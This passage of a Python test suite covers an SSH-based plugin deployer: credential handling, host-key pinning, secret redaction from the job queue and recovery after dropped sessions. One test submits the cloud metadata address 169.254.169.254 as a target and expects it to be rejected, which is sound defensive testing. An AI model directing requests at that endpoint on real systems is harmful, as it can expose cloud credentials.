            "owned_installations": [managed_inst_id],
            "ssh_targets": [
                {
                    "installation_id": managed_inst_id,
                    "remote_node_id": str(paired_node_id),
                    "ssh_host": "192.168.1.90",
                    "ssh_port": 22,
                    "ssh_username": "ubuntu",
                    "expected_host_key_fingerprint": fp_value,
                    "auth_method": "private_key",
                    "runtime_mode": "container",
                    "host_port": 8005,
                }
            ],
        }
    )

    monkeypatch.setattr(deployments_api, "get_plugin_deploy_store", lambda: store)

    admin = IdentityActorFacts(
        id=uuid.uuid4(),
        name="Admin",
        email="admin@example.com",
        role=UserRole.SUPER_ADMIN,
        is_active=True,
    )
    fake_db = MagicMock()
    fake_db.commit = AsyncMock()
    fake_db.rollback = AsyncMock()

    test_app = FastAPI()
    test_app.include_router(deployments_api.router, prefix="/api/v1")
    test_app.include_router(remote_nodes_api.router, prefix="/api/v1")
    test_app.dependency_overrides[get_current_user] = lambda: admin
    test_app.dependency_overrides[require_plugin_deployer_auth] = lambda: admin
    test_app.dependency_overrides[get_db] = lambda: fake_db

    nodes_map = {
        paired_node_id: {
            "id": str(paired_node_id),
            "name": "Remote 90",
            "ssh_host": "192.168.1.90",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "host_key_fingerprint": fp_value,
            "status": "paired",
            "key_generation": 1,
        },
        meta_node_id: {
            "id": str(meta_node_id),
            "name": "Meta Blocked",
            "ssh_host": "169.254.169.254",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "host_key_fingerprint": fp_value,
            "status": "paired",
            "key_generation": 1,
        },
    }

    async def _fake_get_node(_db, nid: uuid.UUID):
        return nodes_map.get(nid)

    async def _fake_unwrap(_db, nid: uuid.UUID):
        row = nodes_map.get(nid)
        if row is None or row["status"] != "paired":
            raise RemoteNodeError("remote_node_not_paired", "unpaired", status_code=409)
        return {
            "remote_node_id": row["id"],
            "name": row["name"],
            "ssh_host": row["ssh_host"],
            "ssh_port": row["ssh_port"],
            "ssh_username": row["ssh_username"],
            "expected_host_key_fingerprint": row["host_key_fingerprint"],
            "auth_method": "private_key",
            "ssh_private_key": secret_priv,
            "key_generation": row["key_generation"],
            "ssh_key_comment": f"yoao-node:{nid}:g1",
        }

    with (
        patch(
            "app.api.v1.admin_plugin_deployments.AuditService.log",
            new=AsyncMock(),
        ),
        patch(
            "app.services.remote_compute_nodes.probe_ssh_host_fingerprint",
            return_value={
                "host": "192.168.1.90",
                "port": 22,
                "key_type": "ssh-ed25519",
                "fingerprint": fp_value,
            },
        ),
        patch(
            "app.services.remote_compute_nodes.get_remote_compute_node",
            side_effect=_fake_get_node,
        ),
        patch(
            "app.services.remote_compute_nodes.unwrap_paired_node_credential_for_runtime",
            side_effect=_fake_unwrap,
        ),
    ):
        client = TestClient(test_app)

        meta_resp = client.post(
            "/api/v1/admin/remote-nodes/fingerprint",
            json={"ssh_host": "169.254.169.254", "ssh_port": 22},
        )
        assert meta_resp.status_code == 422

        fp_resp = client.post(
            "/api/v1/admin/remote-nodes/fingerprint",
            json={"ssh_host": "192.168.1.90", "ssh_port": 22},
        )
        assert fp_resp.status_code == 200
        assert fp_resp.json()["fingerprint"] == fp_value

        meta_job_resp = client.post(
            "/api/v1/admin/plugin-deployments/jobs",
            json={
                "action": "deploy_inference_ssh",
                "expected_deployment": "local",
                "expected_runner_id": "runner-local-1",
                "deploy_ssh": {
                    "name": "meta-blocked",
                    "remote_node_id": str(meta_node_id),
                    "runtime_mode": "container",
                    "image": f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'b' * 64}",
                    "host_port": 8005,
                },
            },
        )
        assert meta_job_resp.status_code == 422

        raw_pw_resp = client.post(
            "/api/v1/admin/plugin-deployments/jobs",
            json={
                "action": "deploy_inference_ssh",
                "expected_deployment": "local",
                "expected_runner_id": "runner-local-1",
                "deploy_ssh": {
                    "name": "raw-pw-rejected",
                    "remote_node_id": str(paired_node_id),
                    "ssh_password": "pw",
                    "runtime_mode": "container",
                    "image": f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'b' * 64}",
                    "host_port": 8005,
                },
            },
        )
        assert raw_pw_resp.status_code == 422

        fake_id_resp = client.post(
            "/api/v1/admin/plugin-deployments/jobs",
            json={
                "action": "manage_inference_ssh",
                "expected_deployment": "local",
                "expected_runner_id": "runner-local-1",
                "manage_ssh": {
                    "installation_id": "ssh-abc123",
                    "remote_node_id": str(paired_node_id),
                    "runtime_mode": "container",
                    "operation": "logs",
                },
            },
        )
        assert fake_id_resp.status_code == 422

        submit_resp = client.post(
            "/api/v1/admin/plugin-deployments/jobs",
            json={
                "action": "deploy_inference_ssh",
                "expected_deployment": "local",
                "expected_runner_id": "runner-local-1",
                "deploy_ssh": {
                    "name": "remote-ocr",
                    "remote_node_id": str(paired_node_id),
                    "runtime_mode": "container",
                    "image": f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'b' * 64}",
                    "host_port": 8005,
                    "source_tier": "official",
                },
            },
        )
        assert submit_resp.status_code == 202
        job_data = submit_resp.json()
        assert secret_priv not in json.dumps(job_data)

        job_file = queue_dir / f"{job_data['id']}.json"
        raw_disk = job_file.read_text(encoding="utf-8")
        assert secret_priv not in raw_disk
        assert "ssh_password" not in raw_disk
        assert "ssh_private_key" not in raw_disk
        persisted = json.loads(raw_disk)
        assert persisted["payload"]["remote_node_id"] == str(paired_node_id)

        claimed = store.claim_next_job(deployment="local", runner_id="runner-local-1")
        assert claimed is not None and claimed["id"] == job_data["id"]

        cred_wrong = client.post(
            "/api/v1/admin/plugin-deployments/runners/paired-node-credentials",
            json={
                "job_id": job_data["id"],
                "deployment": "wrong-node",
                "runner_id": "runner-local-1",
                "remote_node_id": str(paired_node_id),
            },
        )
        assert cred_wrong.status_code == 409

        cred_ok = client.post(
            "/api/v1/admin/plugin-deployments/runners/paired-node-credentials",
            json={
                "job_id": job_data["id"],
                "deployment": "local",
                "runner_id": "runner-local-1",
                "remote_node_id": str(paired_node_id),
            },
        )
        assert cred_ok.status_code == 200
        assert cred_ok.json()["ssh_private_key"] == secret_priv

        nodes_map[paired_node_id]["status"] = "unpaired"
        cred_revoked = client.post(
            "/api/v1/admin/plugin-deployments/runners/paired-node-credentials",
            json={
                "job_id": job_data["id"],
                "deployment": "local",
                "runner_id": "runner-local-1",
                "remote_node_id": str(paired_node_id),
            },
        )
        assert cred_revoked.status_code == 409


def test_recovered_ssh_install_tracks_only_the_verified_source(tmp_path: Path) -> None:
    from app.services.plugin_update_service import PluginUpdateStateStore

    store = PluginDeployJobStore(tmp_path / "queue")
    states = PluginUpdateStateStore(store.directory)
    node = {"deployment": "local", "runner_id": "runner-1"}
    store.record_node_heartbeat(
        {
            **node,
            "allowed_image_hosts": ["ghcr.io"],
            "docker_network": "yoao-plugins",
            "allowed_ports": [18100],
            "available_gpus": [],
            "owned_installations": [],
        }
    )
    git = {
        "repo": "YOAO-Labs/YOAO-Plugins",
        "ref": "main",
        "subdir": "plugins/inference/sam3",
        "commit_sha": "a" * 40,
    }
    job = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "sam3",
            "name": "sam3",
            "remote_node_id": str(uuid.uuid4()),
            "ssh_host": "192.168.1.90",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": "SHA256:" + "A" * 43,
            "host_port": 18100,
            "runtime_mode": "uv_venv",
            "git_source": git,
            "source_tier": "official",
            "catalog_verified_official": True,
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment=node["deployment"],
        expected_runner_id=node["runner_id"],
    )
    iid = str(uuid.uuid4())
    store.publish(job["id"])
    store.claim_next_job(**node)
    store.append_progress(
        **node,
        job_id=job["id"],
        phase="activating",
        status="failed",
        uncertain=True,
        result={"installation_id": iid},
    )
    receipt = {
        "job_id": job["id"],
        "reconciled_job_id": job["id"],
        "installation_id": iid,
        "verified": True,
        "operation": "recover",
        "status": "active",
        "source_kind": "git_source",
        "git_source": git,
        "source_tree_sha256": "b" * 64,
    }

    def recover(**changes):
        return store.reconcile_job(
            **node,
            job_id=job["id"],
            result={**receipt, **changes},
            verified_clean=True,
            message="Recovered SSH launch",
        )

    with pytest.raises(DeployerValidationError):
        recover(installation_id=str(uuid.uuid4()))
    with pytest.raises(DeployerValidationError):
        recover(git_source={**git, "commit_sha": "e" * 40})
    assert states.read(iid)["installed_source_tree_sha256"] is None
    assert recover()["status"] == "succeeded"
    state = states.read(iid)
    assert state["installed_source_tree_sha256"] == "b" * 64
    assert state["tracked_source"] == {"git_source": git, "source_tier": "official"}


def test_store_rejects_raw_ssh_secret_and_unowned_manage_target(tmp_path: Path) -> None:
    store = PluginDeployJobStore(tmp_path)
    store.record_node_heartbeat(
        {
            "deployment": "local",
            "runner_id": "runner-1",
            "allowed_image_hosts": ["ghcr.io"],
            "docker_network": "yoao-plugins",
            "allowed_ports": [18100],
            "available_gpus": [],
            "owned_installations": [],
        }
    )
    with pytest.raises(DeployerValidationError, match="禁止写入持久化任务队列"):
        store.reserve(
            action="deploy_inference_ssh",
            payload={
                "name": "bad",
                "remote_node_id": str(uuid.uuid4()),
                "ssh_host": "192.168.1.90",
                "ssh_port": 22,
                "ssh_username": "ubuntu",
                "expected_host_key_fingerprint": "SHA256:" + "A" * 43,
                "ssh_password": "leaked-password",
                "runtime_mode": "container",
                "image": f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'a' * 64}",
                "host_port": 8005,
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="local",
            expected_runner_id="runner-1",
        )

    with pytest.raises(DeployerValidationError, match="不由部署节点 local 纳管"):
        store.reserve(
            action="manage_inference_ssh",
            payload={
                "installation_id": str(uuid.uuid4()),
                "remote_node_id": str(uuid.uuid4()),
                "expected_revision": 1,
                "ssh_host": "192.168.1.90",
                "ssh_port": 22,
                "ssh_username": "ubuntu",
                "expected_host_key_fingerprint": "SHA256:" + "A" * 43,
                "runtime_mode": "container",
                "operation": "logs",
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="local",
            expected_runner_id="runner-1",
        )


def test_mid_launch_ssh_drop_preserves_requires_inspection_blocks_duplicate_retry_and_supports_prepared_uninstall(
    tmp_path: Path,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'9' * 43}"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'e' * 64}"
    img_id = f"sha256:{'8' * 64}"
    orphan_cid = "7" * 64
    manifest_json = json.dumps(_sample_oci_manifest_dict())

    remote_box: dict[str, object] = {
        "containers_started": 0,
        "container_id": None,
        "drop_ssh": False,
        "inst_id": None,
        "job_id": None,
        "reg_id": None,
    }

    def _drop_handler(cmd: str, _client: _FakeSshClient) -> tuple[int, str, str]:
        if remote_box["drop_ssh"]:
            raise RuntimeError("SSH session dropped mid-launch")
        if cmd == "uname -sm":
            return 0, "Linux x86_64\n", ""
        if cmd.startswith("cat /proc/sys/kernel/random/boot_id"):
            return 0, "boot-drop-1\n", ""
        if "docker info --format" in cmd:
            return 0, "27.1.1|{}|runc\n", ""
        if "command -v uv" in cmd:
            return 0, "/usr/local/bin/uv\n", ""
        if "df -Pm ." in cmd:
            return 0, "64000\n", ""
        if "nvidia-smi" in cmd:
            return 1, "", ""
        if "in_use=(c.connect_ex" in cmd:
            return (0 if remote_box["container_id"] else 1), "", ""
        if "docker image inspect --format" in cmd:
            return 0, f"{img_id}|amd64|linux|{json.dumps([image_ref])}\n", ""
        if cmd.startswith("docker image inspect "):
            payload = [
                {
                    "Id": img_id,
                    "Architecture": "amd64",
                    "Config": {"Labels": {"io.yoao.plugin.manifest": manifest_json}},
                }
            ]
            return 0, json.dumps(payload) + "\n", ""
        if "docker inspect --format '{{.Id}}'" in cmd:
            if remote_box["container_id"]:
                return 0, str(remote_box["container_id"]) + "\n", ""
            return 1, "", "No such container"
        if "mkdir -p -m 0700" in cmd and "realpath" in cmd:
            return 0, "/home/ubuntu/.local/share/yoao/plugins/instances/drop-inst\n", ""
        if cmd.startswith("docker run -d "):
            remote_box["containers_started"] = int(remote_box["containers_started"]) + 1  # type: ignore[arg-type]
            remote_box["container_id"] = orphan_cid
            for token in cmd.split():
                clean = token.strip("'")
                if clean.startswith("io.yoao.plugin.installation="):
                    remote_box["inst_id"] = clean.split("=", 1)[1]
                elif clean.startswith("io.yoao.plugin.deploy_job="):
                    remote_box["job_id"] = clean.split("=", 1)[1]
                elif clean.startswith("io.yoao.plugin.registry="):
                    remote_box["reg_id"] = clean.split("=", 1)[1]
            remote_box["drop_ssh"] = True
            return 0, orphan_cid + "\n", ""
        if "docker inspect --format" in cmd and "io.yoao.plugin.installation" in cmd:
            if not remote_box["container_id"]:
                return 1, "", "No such container"
            if "io.yoao.plugin.deploy_job" in cmd:
                return (
                    0,
                    f"{orphan_cid}|{img_id}|true|{remote_box['job_id']}|{remote_box['inst_id']}|{remote_box['reg_id']}",
                    "",
                )
            return (
                0,
                f"{remote_box['container_id']}|{img_id}|true|{remote_box['inst_id']}\n",
                "",
            )
        if cmd.startswith("docker rm -f "):
            remote_box["container_id"] = None
            return 0, "removed\n", ""
        if cmd.startswith("rm -rf "):
            return 0, "", ""
        return 0, "", ""

    drop_node_id = str(uuid.uuid4())
    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://127.0.0.1:8000",
        state_root=tmp_path / "runner-drop-state",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-api-tok",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "paired-drop-key",
        },
        ssh_client_factory=lambda **_kw: _FakeSshClient(_drop_handler),
        remote_endpoint_prober=lambda _h, _p, _t: (
            {"ready": True, "compute": {"effective_device": "cpu"}},
            {},
        ),
    )
    runner.write_heartbeat()

    j1 = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "catalog_id": "rapidocr",
            "name": "remote-drop-ocr",
            "remote_node_id": drop_node_id,
            "ssh_host": "192.168.10.95",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8015,
            "source_tier": "official",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j1["id"])
    failed_drop = runner.poll_once()
    assert failed_drop is not None
    assert failed_drop["status"] == "failed"
    assert failed_drop["requires_inspection"] is True
    assert remote_box["containers_started"] == 1
    assert remote_box["container_id"] == orphan_cid
    prepared_inst_id = str(remote_box["inst_id"])
    assert plugins_api.get(prepared_inst_id).installation.status == "prepared"
    assert ("cancel_prepared", prepared_inst_id) not in plugins_api.calls

    with pytest.raises(DeployerConflict):
        store.reserve(
            action="deploy_inference_ssh",
            payload={
                "catalog_id": "rapidocr",
                "name": "remote-drop-ocr",
                "remote_node_id": drop_node_id,
                "ssh_host": "192.168.10.95",
                "ssh_port": 22,
                "ssh_username": "ubuntu",
                "expected_host_key_fingerprint": fp,
                "runtime_mode": "container",
                "image": image_ref,
                "host_port": 8015,
                "source_tier": "official",
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="local",
            expected_runner_id=runner.runner_id,
        )
    assert remote_box["containers_started"] == 1

    remote_box["drop_ssh"] = False
    runner.write_heartbeat()
    j_cleanup = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": prepared_inst_id,
            "remote_node_id": drop_node_id,
            "expected_revision": 1,
            "ssh_host": "192.168.10.95",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_cleanup["id"])
    cleaned = runner.poll_once()
    assert cleaned is not None and cleaned["status"] == "succeeded", cleaned
    assert remote_box["container_id"] is None
    assert ("cancel_prepared", prepared_inst_id) in plugins_api.calls
    assert ("quiesce", prepared_inst_id) not in plugins_api.calls
    assert ("retire", prepared_inst_id) not in plugins_api.calls
    assert store.read(f"{j1['id']}.json")["requires_inspection"] is False
    assert store.pending_inspection_jobs(deployment="local") == []


def test_ssh_preflight_uv_path_and_nonroot_container_user(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    ssh_mod = plugin_ssh_deployer
    seen_cmds: list[str] = []

    def fake_exec(client, cmd: str, *, timeout: float = 30.0):
        seen_cmds.append(cmd)
        if cmd == "uname -sm":
            return 0, "Linux x86_64\n", ""
        if "docker info" in cmd:
            return 0, "Server Version: 29.1.0\n", ""
        if "command -v uv" in cmd:
            assert "$HOME/.local/bin" in cmd
            return 0, "/home/ubuntu/.local/bin/uv\n", ""
        if "connect_ex" in cmd:
            return 1, "", ""
        if "python3 -c" in cmd:
            return 0, "3.12.4\n", ""
        if "df -Pm" in cmd:
            return 0, "50000\n", ""
        if "nvidia-smi" in cmd:
            return 1, "", "no gpu"
        if "docker inspect --format '{{.Id}}'" in cmd:
            return 1, "", "No such container"
        if "mkdir -p -m 0700" in cmd and "realpath" in cmd:
            return 0, "/home/ubuntu/.local/share/yoao/plugins/instances/inst-1\n", ""
        if cmd == "id -u && id -g":
            return 0, "1000\n1000\n", ""
        if "docker run -d" in cmd:
            assert "--user 1000:1000" in cmd
            return 0, "a" * 64 + "\n", ""
        if (
            "docker inspect --format '{{.Id}}|{{.Image}}|{{.State.Running}}|{{.State.StartedAt}}'"
            in cmd
        ):
            return 0, f"{'a' * 64}|sha256:{'b' * 64}|true|2026-12-19T00:00:00Z\n", ""
        return 0, "", ""

    monkeypatch.setattr(ssh_mod, "_exec_fixed", fake_exec)
    monkeypatch.setattr(ssh_mod, "_write_remote_private_file", lambda *a, **k: None)

    facts = ssh_mod.inspect_remote_host(object(), target_port=18900)
    assert facts.uv_available is True

    launched = ssh_mod.deploy_remote_container(
        object(),
        installation_id="inst-1",
        registry_id="inst-1",
        image_ref=f"ghcr.io/yoao-labs/yolo@sha256:{'c' * 64}",
        host_port=18900,
        container_port=8000,
        cpus=1,
        auth_token="tok-123",
        facts=facts,
    )
    assert launched["container_id"] == "a" * 64
    assert any("--user 1000:1000" in c for c in seen_cmds)


def test_ssh_docker_load_image_id_cache_reuse_zero_bytes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    ssh_mod = plugin_ssh_deployer
    expected_id = f"sha256:{'d' * 64}"
    image_ref = f"127.0.0.1:41550/yoao/xh-pushonly@sha256:{'e' * 64}"
    seen_cmds: list[str] = []

    def fake_exec(client, cmd: str, *, timeout: float = 30.0):
        seen_cmds.append(cmd)
        if cmd == "uname -sm":
            return 0, "Linux x86_64\n", ""
        if "docker info" in cmd:
            return 0, "Server Version: 29.10.2\n", ""
        if "command -v uv" in cmd:
            return 0, "/home/tyjt/.local/bin/uv\n", ""
        if "connect_ex" in cmd:
            return 1, "", ""
        if "python3 -c" in cmd:
            return 0, "3.10.12\n", ""
        if "df -Pm" in cmd:
            return 0, "50000\n", ""
        if "nvidia-smi" in cmd:
            return 1, "", ""
        if "docker image inspect" in cmd and image_ref in cmd:
            return 1, "", "Error: No such image"
        if "docker image inspect" in cmd and expected_id in cmd:
            if ".Os" in cmd:
                return 0, f"{expected_id}|amd64|linux\n", ""
            return 0, f"{expected_id}|amd64|[]\n", ""
        return 0, "", ""

    monkeypatch.setattr(ssh_mod, "_exec_fixed", fake_exec)

    facts = ssh_mod.inspect_remote_host(
        object(),
        target_port=18900,
        image_ref=image_ref,
        expected_image_id=expected_id,
    )
    assert facts.remote_has_image is True
    assert facts.remote_image_id == expected_id

    transfer = ssh_mod.ensure_remote_image(
        object(),
        image_ref=image_ref,
        facts=facts,
        expected_arch="amd64",
        expected_image_id=expected_id,
    )
    assert transfer.strategy == "reused_existing"
    assert transfer.ssh_bytes_transferred == 0
    assert transfer.verified_image_id == expected_id
    assert transfer.image_target == expected_id
    assert not any("docker pull" in c for c in seen_cmds)


def test_ssh_update_carries_forward_identical_asset_approval(tmp_path: Path) -> None:
    from yoao.contracts.inference.plugin_assets import (
        PluginAssetApprovalState,
        PluginAssetApprovalUpdate,
        PluginAssetDescriptor,
        PluginAssetSelection,
    )

    asset_sha = hashlib.sha256(b'{"files":[]}').hexdigest()
    old_id = str(uuid.uuid4())
    cand_id = str(uuid.uuid4())
    old_art = f"127.0.0.1:41550/yoao/xh-infer@sha256:{'1' * 64}"
    cand_art = f"127.0.0.1:41550/yoao/xh-infer@sha256:{'2' * 64}"
    prev_desc = PluginAssetDescriptor(
        schema_version=1,
        plugin_id="yoao.infer.xhdemo",
        plugin_version="1.0.0",
        artifact=old_art,
        asset_manifest_sha256=asset_sha,
        selections=[
            PluginAssetSelection(
                model_id="xh-detector", variants={}, asset_free=True, assets=[]
            )
        ],
    )
    prev_state = PluginAssetApprovalState.model_validate(
        {
            "revision": 1,
            "decision": {
                "expected_revision": 0,
                "expected_installation_revision": 3,
                "descriptor": prev_desc.model_dump(mode="json"),
                "descriptor_sha256": prev_desc.sha256(),
                "approved": [{"model_id": "xh-detector", "variants": {}}],
                "inventory": [],
                "container_id": "1" * 64,
                "image_id": f"sha256:{'a' * 64}",
            },
        }
    )

    recorded: list[tuple[str, PluginAssetApprovalUpdate]] = []

    class _FakePlugins:
        def asset_approval(self, inst_id: str) -> PluginAssetApprovalState:
            assert inst_id == old_id
            return prev_state

        def set_asset_approval(
            self, inst_id: str, upd: PluginAssetApprovalUpdate
        ) -> PluginAssetApprovalState:
            recorded.append((inst_id, upd))
            return prev_state

    class _FakeApiClient:
        plugins = _FakePlugins()

    class _FakeModel:
        id = "xh-detector"

    class _FakeManifest:
        plugin_id = "yoao.infer.xhdemo"
        version = "1.1.0"
        asset_manifest_sha256 = asset_sha
        models = [_FakeModel()]

    class _FakeInst:
        revision = 3
        manifest = _FakeManifest()

    class _FakeResp:
        installation = _FakeInst()

    class _FakeReporter:
        def log(self, *_a, **_k) -> None:
            pass

    runner = object.__new__(runner_mod.PluginDeployerRunner)
    runner.api_client = _FakeApiClient()
    carried = runner._carry_forward_ssh_candidate_asset_approval(
        previous_installation_id=old_id,
        candidate_installation_id=cand_id,
        candidate_resp=_FakeResp(),
        pinned_image=cand_art,
        container_id="2" * 64,
        image_id=f"sha256:{'b' * 64}",
        reporter=_FakeReporter(),
    )
    assert carried is True
    assert len(recorded) == 1
    target_id, upd = recorded[0]
    assert target_id == cand_id
    assert upd.container_id == "2" * 64
    assert upd.image_id == f"sha256:{'b' * 64}"
    assert upd.descriptor.plugin_version == "1.1.0"
    assert upd.descriptor.artifact == cand_art
    assert upd.descriptor.asset_manifest_sha256 == asset_sha
    assert upd.expected_installation_revision == 3


@pytest.mark.parametrize("resolution", ["stop", "recover"])
def test_ssh_restart_disconnect_pending_start_job_reconcile_and_stale_stop_rejection(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, resolution: str
) -> None:
    """R3: SSH receipt separates install_job_id vs pending_start_job_id; disabled instance reconciles by restart job ID; stale stops & mismatches are rejected without retaining secrets."""
    ops_dir = tmp_path / "ops"
    state_root = tmp_path / "state"
    state_root.mkdir(mode=0o700, exist_ok=True)
    store = PluginDeployJobStore(ops_dir)
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'A' * 43}"
    pinned_img = f"ghcr.io/yoao-labs/rapidocr@sha256:{'a' * 64}"
    img_id = f"sha256:{'1' * 64}"
    cid_gen1 = "1" * 64
    cid_gen2 = "2" * 64

    remote_state: dict[str, object] = {
        "cid": cid_gen1,
        "last_job_id": None,
        "stop_calls": [],
    }
    manifest = PluginManifest.model_validate(_sample_manifest_dict(artifact=pinned_img))
    facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=False,
        uv_available=True,
        free_disk_mb=40960,
        gpus=[],
        nvidia_driver_version=None,
        port_in_use=False,
        python_version="3.12.4",
        host_boot_id="ssh-boot-r3-1",
    )

    monkeypatch.setattr(
        plugin_ssh_deployer, "inspect_remote_host", lambda *a, **k: facts
    )
    monkeypatch.setattr(
        plugin_ssh_deployer, "validate_remote_host_preflight", lambda *a, **k: None
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **k: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=img_id,
            verified_arch="amd64",
            verified_digest="a" * 64,
            image_target=pinned_img,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **k: {
            "manifest": manifest,
            "image_id": img_id,
            "qualification_command": None,
        },
    )

    def _fake_deploy_remote(*a, **kw):
        remote_state["cid"] = cid_gen1
        remote_state["last_job_id"] = kw.get("job_id")
        return {
            "container_id": cid_gen1,
            "image_id": img_id,
            "host_boot_id": "ssh-boot-r3-1",
        }

    def _fake_manage_remote(client, *, operation: str, restart_spec=None, **kw):
        if operation == "restart":
            remote_state["cid"] = cid_gen2
            remote_state["last_job_id"] = (restart_spec or {}).get("job_id")
            return {
                "container_id": cid_gen2,
                "started_at": "2026-12-18T10:00:00Z",
                "image_id": img_id,
                "host_boot_id": "ssh-boot-r3-1",
            }
        if operation in {"stop", "uninstall"}:
            remote_state["stop_calls"].append(
                (operation, kw.get("expected_container_id"))
            )  # type: ignore[union-attr]
            return {"stopped": True}
        return {"ok": True}

    def _inspect_launch(cmd, _client):
        if "docker inspect" in cmd:
            return (
                0,
                f"{remote_state['cid']}|{img_id}|true|{remote_state['last_job_id']}|{inst_id}|{plugins_api.get(inst_id).registry_id}|2026-12-18T10:00:00Z",
                "",
            )
        return 1, "", ""

    monkeypatch.setattr(
        plugin_ssh_deployer, "deploy_remote_container", _fake_deploy_remote
    )
    monkeypatch.setattr(
        plugin_ssh_deployer, "manage_remote_instance", _fake_manage_remote
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "verify_remote_instance_identity",
        lambda *a, **k: {"ok": True, "container_id": remote_state["cid"]},
    )

    creds_seen: list[dict] = []

    def _open_ssh(**kw):
        if kw.get("expected_fingerprint") != fp:
            raise plugin_ssh_deployer.SshDeployError("SSH 主机指纹不匹配，拒绝接管")
        return _FakeSshClient(_inspect_launch)

    r3_node_id = str(uuid.uuid4())

    def _consume_cred(nid: str, **kw):
        return {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": f"paired-priv-key-{nid}",
        }

    fail_next_activate = {"flag": False}
    orig_activate = plugins_api.activate

    def _flaky_activate(inst_id: str, req):
        if fail_next_activate["flag"]:
            fail_next_activate["flag"] = False
            raise RuntimeError("network dropped before activate receipt")
        return orig_activate(inst_id, req)

    plugins_api.activate = _flaky_activate  # type: ignore[method-assign]

    runner = runner_mod.PluginDeployerRunner(
        deployment="ssh-r3",
        api_url="http://127.0.0.1:8000",
        store=store,
        state_root=state_root,
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18220],
        api_client=SimpleNamespace(plugins=plugins_api),
        runtime=SimpleNamespace(),
        ssh_credential_consumer=_consume_cred,
        ssh_client_factory=_open_ssh,
        remote_endpoint_prober=lambda h, p, tok: ({"ready": True, "device": "cpu"}, {}),
        retirement_checker=lambda _id: None,
        runner_id="runner-ssh-r3",
    )
    runner.write_heartbeat()
    orig_open_pinned = runner._open_pinned_ssh_client

    def _spy_open_pinned(**kw):
        creds_seen.append(kw["cred"])
        return orig_open_pinned(**kw)

    monkeypatch.setattr(runner, "_open_pinned_ssh_client", _spy_open_pinned)

    deploy_job = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "name": "rapidocr-ssh-r3",
            "image": pinned_img,
            "remote_node_id": r3_node_id,
            "ssh_host": "10.20.0.88",
            "ssh_port": 22,
            "ssh_username": "yoao",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "host_port": 18220,
            "cpus": 2,
            "source_tier": "official",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="ssh-r3",
        expected_runner_id="runner-ssh-r3",
    )
    store.publish(deploy_job["id"])
    dep_done = runner.poll_once()
    assert dep_done is not None and dep_done["status"] == "succeeded"
    inst_id = dep_done["result"]["installation_id"]
    rev_v1 = plugins_api.get(inst_id).installation.revision

    fail_next_activate["flag"] = True
    restart_job = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": r3_node_id,
            "expected_revision": rev_v1,
            "expected_launch_identity": {"container_id": cid_gen1},
            "ssh_host": "10.20.0.88",
            "ssh_port": 22,
            "ssh_username": "yoao",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "restart",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="ssh-r3",
        expected_runner_id="runner-ssh-r3",
    )
    store.publish(restart_job["id"])
    restart_done = runner.poll_once()
    assert restart_done is not None and restart_done["status"] == "failed"
    assert restart_done["requires_inspection"] is True
    assert plugins_api.get(inst_id).installation.status == "disabled"

    receipt_after_drop = json.loads(
        (state_root / inst_id / "receipt.json").read_text(encoding="utf-8")
    )
    assert receipt_after_drop["install_job_id"] == deploy_job["id"]
    assert receipt_after_drop["pending_start_job_id"] == restart_job["id"]
    assert receipt_after_drop["requires_inspection"] is True

